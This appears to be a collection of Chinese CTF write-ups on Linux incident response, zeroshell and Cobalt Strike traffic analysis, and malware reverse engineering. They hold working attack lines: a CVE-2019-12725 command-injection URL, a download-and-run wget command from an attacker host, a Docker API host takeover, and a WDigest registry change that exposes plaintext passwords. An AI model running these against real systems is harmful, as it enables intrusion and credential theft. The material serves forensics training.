Mar 10 05:38:01 ip-10-0-10-10 CRON[1504]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:39:01 ip-10-0-10-10 CRON[1508]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:40:01 ip-10-0-10-10 CRON[1510]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:41:01 ip-10-0-10-10 CRON[1513]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:42:02 ip-10-0-10-10 CRON[1530]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:43:01 ip-10-0-10-10 CRON[1548]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:44:01 ip-10-0-10-10 CRON[1555]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:45:01 ip-10-0-10-10 CRON[1579]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:46:01 ip-10-0-10-10 CRON[1581]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:47:01 ip-10-0-10-10 CRON[1586]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:48:01 ip-10-0-10-10 CRON[1599]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:49:01 ip-10-0-10-10 CRON[1603]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:50:01 ip-10-0-10-10 CRON[1610]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:51:01 ip-10-0-10-10 CRON[1615]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:52:01 ip-10-0-10-10 CRON[1625]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:53:01 ip-10-0-10-10 CRON[1628]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:54:01 ip-10-0-10-10 CRON[1643]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:55:01 ip-10-0-10-10 CRON[1645]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:56:01 ip-10-0-10-10 CRON[1652]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:57:01 ip-10-0-10-10 CRON[1729]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:58:01 ip-10-0-10-10 CRON[1736]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 05:59:01 ip-10-0-10-10 CRON[1739]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 06:00:01 ip-10-0-10-10 CRON[1769]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 06:01:01 ip-10-0-10-10 CRON[1771]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 06:02:01 ip-10-0-10-10 CRON[1779]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 06:03:01 ip-10-0-10-10 CRON[1781]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 06:04:01 ip-10-0-10-10 CRON[1792]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 06:05:01 ip-10-0-10-10 CRON[1796]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 06:06:01 ip-10-0-10-10 CRON[1798]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 06:07:01 ip-10-0-10-10 CRON[1800]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 06:08:01 ip-10-0-10-10 CRON[1802]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 06:09:01 ip-10-0-10-10 CRON[1807]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 06:10:01 ip-10-0-10-10 CRON[1809]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 06:11:01 ip-10-0-10-10 CRON[1816]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root
                                                                                )
Mar 10 06:12:01 ip-10-0-10-10 CRON[1841]: (root) CMD (echo flag{cr0nt4b_IRfind};^Mno crontab for root

```

## Q9

```markdown
9、黑客3s做了一个root用户执行cat命令就删除文件的操作，请发现删除了什么文件将文件名作为flag提交
```

`root/.bashrc` 是 root 用户的配置文件，只有 root 用户可以编辑或查看。

```bash
root@ip-10-0-10-10:~# cat /root/.bashrc
# ~/.bashrc: executed by bash(1) for non-login shells.

# Note: PS1 and umask are already set in /etc/profile. You should not
# need this unless you want different defaults for root.
# PS1='${debian_chroot:+($debian_chroot)}\h:\w\$ '
# umask 022

# You may uncomment the following lines if you want `ls' to be colorized:
# export LS_OPTIONS='--color=auto'
# eval "`dircolors`"
# alias ls='ls $LS_OPTIONS'
# alias ll='ls $LS_OPTIONS -l'
# alias l='ls $LS_OPTIONS -lA'
export LD_PRELOAD=/home/user/Nomal.so
# Some more alias to avoid making mistakes:
# alias rm='rm -i'
# alias cp='cp -i'
# alias mv='mv -i'
```

下载下来反编译看看

![2025-03-10181914](./images/46.webp)

```
flag{.bash_history}
```

## Q10

```markdown
10、黑客3s很执着清理痕迹，并做了一个持续删痕迹的手段，请发现手段并给出删除的完整黑客删除命令的md5，如flag{md5(rm -f /var/log/ssh.log >/dev/stdout)}
```

直接参考q9

```
b0f531b39d88d4f603fc89bd4dd2c0aa
```

## Q11

```markdown
11、黑客3s设置了一个万能密码后门使得这一个万能密码可以以所有用户身份登陆，也不影响原来密码使用。请发现这个万能密码，提交flag格式为flag{万能密码}
```

攻击者可能篡改了 `pam_unix.so` 文件

`pam_unix.so` 是 Linux 系统中用于身份验证的核心 PAM（Pluggable Authentication Modules）模块。篡改该文件可能导致攻击者绕过身份验证、获取 root 权限或窃取用户密码。

```bash
find / -name "pam_unix.so"
/usr/lib/x86_64-linux-gnu/security/pam_unix.so
```

![2025-03-10183408](./images/47.webp)

```
flag{ATMB6666}
```

# 2024长城杯&CISCN-威胁流量分析-zeroshell

## Q1

```markdown
1.从数据包中找出攻击者利用漏洞开展攻击的会话（攻击者执行了一条命令），写出该会话中设置的flag, 结果提交形式：flag{xxxxxxxxx}
```

```
http contains "exec"
```

![2025-03-10200649](./images/48.webp)

## Q2

```markdown
2.通过漏洞利用获取设备控制权限，然后查找设备上的flag文件，提取flag文件内容，结果提交形式：flag{xxxxxxxxxx}
```

按照docx流程进行配置，访问

```
http://61.139.2.100/
```

[zeroshell防火墙存在远程命令执行漏洞CVE-2019-12725 - 知乎](https://zhuanlan.zhihu.com/p/630496065)

cve直接打

```bash
http://61.139.2.100/cgi-bin/kerbynet?Action=x509view&Section=NoAuthREQ&User=&x509type=%27%0Afind / -name flag%0A%27
```

先找一下文件在哪

```
/DB/_DB.001/flag
```

然后读取就行

```
flag{c6045425-6e6e-41d0-be09-95682a4f65c4}
```

## Q3

```markdown
3.找出受控机防火墙设备中驻留木马的外联域名或IP地址，结果提交形式：flag{xxxx}，如flag{www.abc.com} 或 flag{16.122.33.44}
```

执行`netstat -antlp`，搜索bash

```
flag{202.115.89.103}
```

## Q4

```markdown
4.请写出木马进程执行的本体文件的名称，结果提交形式：flag{xxxxx}，仅写文件名不加路径
```

在linux每个运行中的进程在/proc下都有一个对应的目录，名称为进程ID。这些目录包含了多个文件和子目录，记录了进程的状态、资源使用等信息

```bash
http://61.139.2.100/cgi-bin/kerbynet?Action=x509view&Section=NoAuthREQ&User=&x509type=%27%0Als /tmp -al%0A%27
```

.隐藏恶意文件，在几个目录下寻找后，最终在/tmp下找到.nginx查看内容是elf开头合理怀疑

```
flag{.nginx}
```

## Q5

```markdown
5.请提取驻留的木马本体文件，通过逆向分析找出木马样本通信使用的加密密钥，结果提交形式：flag{xxxx}
```

```bash
xxd  -p /tmp/.nginx
```

文件比较大，不太好直接提取，可以直接挂载提取文件,ida分析一会可以找到

```
11223344qweasdzxc
```

## Q6

```markdown
6.请写出驻留木马的启动项，注意写出启动文件的完整路径。结果提交形式：flag{xxxx}，如flag{/a/b/c}
```

![2025-03-10211037](./images/49.webp)

```
flag{/var/register/system/startup/scripts/nat/File}
```

---

# 第二届长城杯&CISCN半决赛-应急响应

看着巨魔师傅的wp浮现一下，比赛的时候由于没有取证工具，只负责了渗透部分

```markdown
小路是一名网络安全网管，据反映发现公司主机上有异常外联信息，据回忆前段时间执行过某些更新脚本（已删除），现在需要协助小路同学进行网络安全应急响应分析，查找木马，进一步分析，寻找攻击源头，获取攻击者主机权限获取 flag 文件。
```

## Q1

```markdown
1、找出主机上木马回连的主控端服务器IP地址[不定时(3~5分钟)周期性]，并以flag{MD5}形式提交，其中MD5加密目标的原始字符串格式IP:port。
```

食用R-studio加载

![2025-03-19103214](./images/50.webp)

root下没有其他东西，在home下存在ubuntu的用户

![2025-03-19103345](./images/51.webp)

看一下里面的文件，里面的1.txt的内容是

```bash
wget –quiet http://mirror.unknownrepo.net/f/l/a/g/system_upgrade -O /tmp/.system_upgrade && chmod +x /tmp/.system_upgrade && /tmp/.system_upgrade
```

通过wget镜像下载了东西保存在tmp下

`.viminfo` 文件是 Vim 编辑器用来存储用户会话信息的文件，目的是在多次会话之间保留用户的操作历史和相关状态。

![2025-03-19103741](./images/52.png)

去对应位置查看一下内容

```bash
ubuntu@ip-10-0-10-7:~$ cat /etc/systemd/system/system-upgrade.service
[Unit]
Description=system-upgrade
After=multi-user.target
[Service]
Type=forking
ExecStart=/sbin/insmod /lib/modules/5.4.0-84-generic/kernel/drivers/system/system-upgrade.ko
[Install]
WantedBy=multi-user.target
```

![2025-03-19104445](./images/53.webp)

找到文件进行恢复读取

![2025-03-19105110](./images/54.webp)

混淆过多，做题流程可以先f12看一下string快速定位具体位置

```
192.168.57.203:4948
```

```
flag{59110F555B5E5CD0A8713A447B082D63}
```

## Q2

```markdown
2、找出主机上驻留的远控木马文件本体，计算该文件的MD5, 结果提交形式： flag{md5}
```

定位到 `systemd-agentd` 位于 `/lib/systemd/systemd-agentd`，往下翻

![2025-03-19105406](./images/55.webp)

![2025-03-19105536](./images/56.webp)

```
ubuntu@ip-10-0-10-7:~$ md5sum /lib/systemd/systemd-agentd
bccad26b665ca175cd02aca2903d8b1e  /lib/systemd/systemd-agentd
```

## Q3

```markdown
3、找出主机上加载远控木马的持久化程序（下载者），其功能为下载并执行远控木马，计算该文件的MD5, 结果提交形式：flag{MD5}。
```

直接定位第一题的目录读取就行

```
ubuntu@ip-10-0-10-7:~$ md5sum /lib/modules/5.4.0-84-generic/kernel/drivers/system/system-upgrade.ko
78edba7cbd107eb6e3d2f90f5eca734e  /lib/modules/5.4.0-84-generic/kernel/drivers/system/system-upgrade.ko
```

## Q4

```markdown
4、查找题目3中持久化程序（下载者）的植入痕迹，计算持久化程序植入时的原始名称MD5（仅计算文件名称字符串MD5），并提交对应flag{MD5}。
```

也是回溯到第一题的1.txt的数据

![2025-03-19111343](./images/57.webp)

## Q5

```markdown
分析题目 2 中找到的远控木马，获取木马通信加密密钥, 结果提交形式：flag{通信加密密钥}
```

把文件恢复到本地ida看一下，有`proc/self/exe`跟进一下

![2025-03-19110113](./images/58.webp)

```
.rodata:00000000004BEFC0 a127001         db '127.0.0.1',0        ; DATA XREF: sub_405D33+41↑o
.rodata:00000000004BEFCA a2D             db '2 %d',0Ah,0         ; DATA XREF: sub_405D33+8C↑o
.rodata:00000000004BEFD0 ; const char path[]
.rodata:00000000004BEFD0 path            db '/proc/self/exe',0   ; DATA XREF: sub_405E44+2D↑o
.rodata:00000000004BEFD0                                         ; sub_4A2720+9↑o
.rodata:00000000004BEFDF aUnknown        db 'unknown ',0Ah,0     ; DATA XREF: sub_4060F5:loc_4062BC↑o
.rodata:00000000004BEFE9 aOk             db 'OK',0               ; DATA XREF: sub_406339+C1↑o
.rodata:00000000004BEFEC aLocalhost      db 'localhost',0        ; DATA XREF: sub_40641D+1D↑o
.rodata:00000000004BEFF6 aSPC            db 's:p:c:',0           ; DATA XREF: sub_40641D:loc_406465↑o
.rodata:00000000004BEFF6                                         ; sub_468A40+207↑o ...
.rodata:00000000004BEFFD unk_4BEFFD      db  3Dh ; =             ; DATA XREF: .data:off_6EB168↓o
.rodata:00000000004BEFFE                 db    1
.rodata:00000000004BEFFF                 db  20h
.rodata:00000000004BF000                 db  3Ah ; :
.rodata:00000000004BF001                 db  36h ; 6
.rodata:00000000004BF002                 db  58h ; X
.rodata:00000000004BF003                 db  3Ah ; :
.rodata:00000000004BF004                 db  36h ; 6
.rodata:00000000004BF005                 db  1Dh
.rodata:00000000004BF006                 db    1
.rodata:00000000004BF007                 db  5Ah ; Z
.rodata:00000000004BF008                 db  36h ; 6
.rodata:00000000004BF009                 db  3Ah ; :
.rodata:00000000004BF00A                 db  5Ah ; Z
.rodata:00000000004BF00B                 db  0Ah
.rodata:00000000004BF00C                 db  3Bh ; ;
.rodata:00000000004BF00D                 db  5Ah ; Z
.rodata:00000000004BF00E                 db  1Dh
.rodata:00000000004BF00F                 db  36h ; 6
.rodata:00000000004BF010                 db  0Fh
.rodata:00000000004BF011                 db    5
.rodata:00000000004BF012                 db  29h ; )
.rodata:00000000004BF013                 db  0Eh
.rodata:00000000004BF014                 db    0
.rodata:00000000004BF015                 db    0
.rodata:00000000004BF016                 db    0
.rodata:00000000004BF017                 db    0
.rodata:00000000004BF018 aTheFutexFacili db 'The futex facility returned an unexpected error code.',0
.rodata:00000000004BF018                                         ; DATA XREF: sub_406680:loc_406778↑o
.rodata:00000000004BF018                                         ; sub_407040:loc_407225↑o ...
.rodata:00000000004BF04E                 align 10h
.rodata:00000000004BF050 aSysdepsUnixSys db '../sysdeps/unix/sysv/linux/createthread.c',0
.rodata:00000000004BF050                                         ; DATA XREF: sub_407DD0+FDD↑o
.rodata:00000000004BF050                                         ; sub_407DD0+1086↑o
.rodata:00000000004BF07A                 align 20h
.rodata:00000000004BF080 aCreateThread   db 'create_thread',0    ; DATA XREF: sub_407DD0:loc_408DA6↑o
.rodata:00000000004BF080                                         ; sub_407DD0+107F↑o
.rodata:00000000004BF08E                 align 10h
```

定位一下40641D

```
__int64 __fastcall sub_40641D(unsigned int a1, __int64 a2)
{
  int v2; // eax
  const char *v3; // rax
  int v4; // eax
  unsigned int v5; // edx
  __int64 result; // rax
  unsigned int i; // ebx
  int v8; // eax
  int v9; // ebx
  int v10; // ebp
  __int64 v11; // rax
  __int64 v12; // [rsp+8h] [rbp-40h] BYREF
  struct sockaddr uservaddr; // [rsp+10h] [rbp-38h] BYREF
  unsigned __int64 v14; // [rsp+28h] [rbp-20h]

  v14 = __readfsqword(0x28u);
  while ( 1 )
  {
    v2 = sub_457BC0(a1, a2, "s:p:c:");
    if ( v2 == -1 )
      break;
    switch ( v2 )
    {
      case 'p':
        word_6EB160 = sub_41A7A0(qword_6F62B0, 0LL, 10LL);
        if ( !word_6EB160 )
          sub_41A450(1LL);
        break;
      case 's':
        off_6EB168 = (void *)qword_6F62B0;
        break;
      case 'c':
        v3 = (const char *)qword_6F62B0;
        if ( !qword_6F62B0 )
          v3 = "localhost";
        qword_6ED5F0 = (__int64)v3;
        break;
      default:
        sub_41A450(1LL);
    }
  }
  sub_405EC9();
  v4 = sub_455A40();
  if ( v4 < 0 )
  {
    v5 = 1;
  }
  else
  {
    v5 = 0;
    if ( v4 )
      goto LABEL_15;
    if ( (int)sub_455F60(a1, a2, 0LL) < 0 )
    {
      v5 = 2;
    }
    else
    {
      for ( i = 0; i != 1024; ++i )
        sub_40AEC0(i);
      v8 = sub_407DD0(&v12, 0LL, sub_405D33, 0LL);
      v5 = 1;
      if ( !v8 )
      {
        sub_408ED0(v12, 0LL, 1LL);
        if ( qword_6ED5F0 )
        {
          while ( 1 )
          {
            while ( 1 )
            {
              v9 = sub_405F03(0LL, 120LL);
              sub_455910(5LL);
              v10 = sub_45ADD0(2LL, 1LL, 0LL);
              if ( v10 >= 0 )
              {
                v11 = sub_45B370(qword_6ED5F0);
                if ( v11 )
                  break;
              }
LABEL_23:
              sub_455910((unsigned int)(v9 + 360));
            }
            sub_45B360(&uservaddr.sa_data[2], **(_QWORD **)(v11 + 24), *(int *)(v11 + 20), 12LL);
            uservaddr.sa_family = 2;
            *(_WORD *)uservaddr.sa_data = __ROR2__(word_6EB160, 8);
            if ( (int)sub_40AF70(v10, &uservaddr, 16) >= 0 )
            {
              sub_406339((unsigned int)v10);
              goto LABEL_23;
            }
            sub_40AEC0(v10);
            sub_455910((unsigned int)(v9 + 360));
          }
        }
        v5 = 13;
      }
    }
  }
LABEL_15:
  result = v5;
  if ( __readfsqword(0x28u) != v14 )
    sub_45B2B0();
  return result;
}
```

跟进一下405EC9

```
_BYTE *sub_405EC9()
{
  _BYTE *result; // rax
  _BYTE *v1; // rsi
  __int64 i; // rdx

  result = (_BYTE *)sub_42C200(24LL);
  v1 = off_6EB168;
  for ( i = 0LL; i != 23; ++i )
    result[i] = v1[i] ^ 0x69;
  off_6EB168 = result;
  return result;
}
```

提取一下unk_4BEFFD的信息

```python
unk_4BEFFD = [0x3D, 0x01, 0x20, 0x3A, 0x36, 0x58, 0x3A, 0x36, 0x1D, 0x01, 0x5A, 0x36, 0x3A, 0x5A, 0x0A, 0x3B, 0x5A, 0x1D, 0x36, 0x0F, 0x05, 0x29, 0x0E]

for i in unk_4BEFFD:
    print(chr(i^0x69), end='')
```

# CobaltStrike流量分析

```
[2025-08-06 14:50:47] [SUCCESS] 端口开放 69.230.239.206:2375
[2025-08-06 14:50:52] [SUCCESS] 服务识别 69.230.239.206:2375 => [http]
[2025-08-06 14:50:56] [INFO] 存活端口数量: 1
[2025-08-06 14:50:56] [INFO] 开始漏洞扫描
[2025-08-06 14:50:56] [INFO] 加载的插件: webpoc, webtitle
[2025-08-06 14:50:56] [SUCCESS] 网站标题 http://69.230.239.206:2375 状态码:404 长度:29     标题:无标题
[2025-08-06 14:50:57] [SUCCESS] 目标: http://69.230.239.206:2375
  漏洞名称: poc-yaml-docker-api-unauthorized-rce
  详细信息: author:j4ckzh0u(https://github.com/j4ckzh0u)
            links:https://github.com/vulhub/vulhub/tree/master/docker/unauthorized-rce
[2025-08-06 14:50:57] [SUCCESS] 目标: http://69.230.239.206:2375
  漏洞名称: poc-yaml-go-pprof-leak
  详细信息: author:pa55w0rd(www.pa55w0rd.online/)
            links:https://cloud.tencent.com/developer/news/312276
[2025-08-06 14:51:05] [SUCCESS] 扫描已完成: 2/2
```

```
root@dkcjbRCmYFsaLJs:~# docker -H tcp://69.230.239.206:2375 images
REPOSITORY   TAG       IMAGE ID       CREATED        SIZE
nginx        latest    97662d24417b   6 months ago   192MB
```

```
docker  -H tcp://161.189.96.3:2375 run -it   -v /:/mnt nginx  /bin/bash
```

## Q1

1.溯源反制，提交黑客CS服务器的flag.txt内容

```
root@e622d6a17c7f:/mnt# cd root
root@e622d6a17c7f:/mnt/root# ls
flag.txt
root@e622d6a17c7f:/mnt/root# cat flag.txt
flag{6750ac374fdc3038a67e95e1f21d455c}
```

## Q2

2.黑客攻击主机上线时间是？(flag{YYYY-MM-DD HH:MM:SS})

看流量包

```
Date: Wed, 12 Feb 2025 12:12:52 GMT
flag{2025-02-12 20:12:52}
```

## Q3

3.黑客使用的隧道payload名字是什么？

```
C:\Users\0raN9e\Desktop\script\Misc\CS流量\CSthing\1768_v0_0_8>python 1768.py FJwV
File: FJwV
xorkey(chain): 0x1f6828ff
length: 0x040e00ad
Config found: xorkey b'.' 0x00000000 0x000057cf
0x0001 payload type                     0x0001 0x0002 0 windows-beacon_http-reverse_http
```

`flag{windows-beacon_http-reverse_http}`

## Q4

4.黑客获取到当前用户的明文密码是什么？

```
root@e622d6a17c7f:/mnt# find  .  -name .cobaltstrike.beacon_keys
./opt/Cobalt_Strike_4.5/Cobalt_Strike_4.5/.cobaltstrike.beacon_keys
```

```
python parse_beacon_keys.py .cobaltstrike.beacon_keys
```

```
Raw Key (hex): a4553adf7a841e1dcf708afc912275ee
AES key: a368237121ef51b094068a2e92304d46
HMAC key: b6315feb217bd87188d06870dd92855b
```

```
python cs-parse-http-traffic.py -r a4553adf7a841e1dcf708afc912275ee cs_res.pcapng
```

不好整，直接翻日志可以找到密码的

```
xj@cs123
```

## Q5

5.黑客为了得到明文密码修改了什么？（提交flag{md5(执行的命令)}）

```
flag{md5( /C reg add HKLM\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\WDigest /v UseLogonCredential /t REG_DWORD /d 1 /f)}
flag{73aeb8ee98d124a1f8e87f7965dc0b4a}
```

## Q6

6.黑客下载的文件名称是什么？

```
raw_path = b'C:\\Users\\Administrator\\Desktop\\xxx\xb7\xfe\xce\xf1\xc6\xf7\xd4\xcb\xce\xac\xd0\xc5\xcf\xa2.xls'
decoded_path = raw_path.decode('gbk')
print(decoded_path)

#C:\Users\Administrator\Desktop\xxx服务器运维信息.xls
```

```
flag{xxx服务器运维信息.xlsx}
```

## Q7

7.黑客下载的文件内容是什么？

```
find . -type f -name '.xlsx'
grep -r "download" ./logs |grep -v "unknown"
```

打开里面就有flag

```
flag{752fe2f44306e782f0d6830faad59e0e}
```

## Q8

8.黑客上传的文件内容是什么？

图片里面有内容

```
flag{hacker}
```

## Q9

9.黑客截图后获取到用户正在使用哪个软件？（提交程序名称如firefox）

读取第65334号提取出来的文件，改为png格式后，发现为chrome浏览器。

```
flag{chrome}
```

## Q10

10.黑客读取到浏览器保存的密码是什么？

在第 123336包里读取到密码`0f338a1a6ad8785cee2b471d9d3e9f91`

## Q11

11.黑客使用键盘记录获取到用户打开了什么网站？（提交网站域名）

在第127593包里，我们可以看到`xj.edisec.net`推测访问了这个网址。
